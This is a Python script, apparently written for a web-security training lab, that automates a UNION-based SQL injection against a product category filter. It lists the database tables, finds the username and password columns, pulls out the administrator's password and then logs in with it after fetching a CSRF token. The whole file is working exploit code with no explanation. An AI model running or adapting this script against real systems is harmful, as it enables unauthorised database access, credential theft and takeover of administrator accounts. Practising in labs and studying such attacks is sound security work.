import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def make_request(s,url,payload):
	r=s.get(url+payload,verify=False,proxies=proxies)
	return r.text

def get_csrf_token(s,url):
	r=s.get(url,verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input",{"name":"csrf"})['value']
	print(csrf)
	return csrf
def get_table_name(s,url):
	payload=f"' union select NULL,table_name FROM information_schema.tables-- -"
	res=make_request(s,url,payload)
	print(res)
	soup=BeautifulSoup(res,'html.parser')
	table_name=soup.find(string=re.compile(r".*users.*"))
	print(f"[+] Table name: {table_name}")
	return table_name

def get_col_names(s,url,table_name):
	payload=f"' union select NULL,column_name from information_schema.columns where table_name='{table_name}'-- -"
	res=make_request(s,url,payload)
	print(res)
	soup=BeautifulSoup(res,'html.parser')
	user_col=soup.find(string=re.compile(r".*username.*"))
	pass_col=soup.find(string=re.compile(r".*password.*"))
	print(f"[+] Username and Password columns are: {user_col} {pass_col}")
	return pass_col,user_col


def get_password(s,url,user_col,pass_col,table_name):
	payload=f"' union select {user_col},{pass_col} from {table_name}-- -"
	res=make_request(s,url,payload)
	soup=BeautifulSoup(res,'html.parser')
	password=soup.find(string='administrator').parent.find_next('td').contents[0]
	print(f"[+] Password is {password}")
	return password

def sqli_database_contents(s,url):
	login_url=url+'/login'
	uri=url+'/filter?category=Gifts'
	table_name=get_table_name(s,uri)
	pass_col,user_col=get_col_names(s,uri,table_name)
	password=get_password(s,uri,user_col,pass_col,table_name)
	print(login_url)
	csrf=get_csrf_token(s,login_url)
	data={'csrf':csrf,'username':'administrator','password':password}
	r=s.post(login_url,data=data,verify=False,proxies=proxies)
	print(r.text)
	if "Log out" in r.text:
		print("[+] Congratulations login was successful")
	else:
		print("[-] Failed login was not successful")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	sqli_database_contents(s,url)

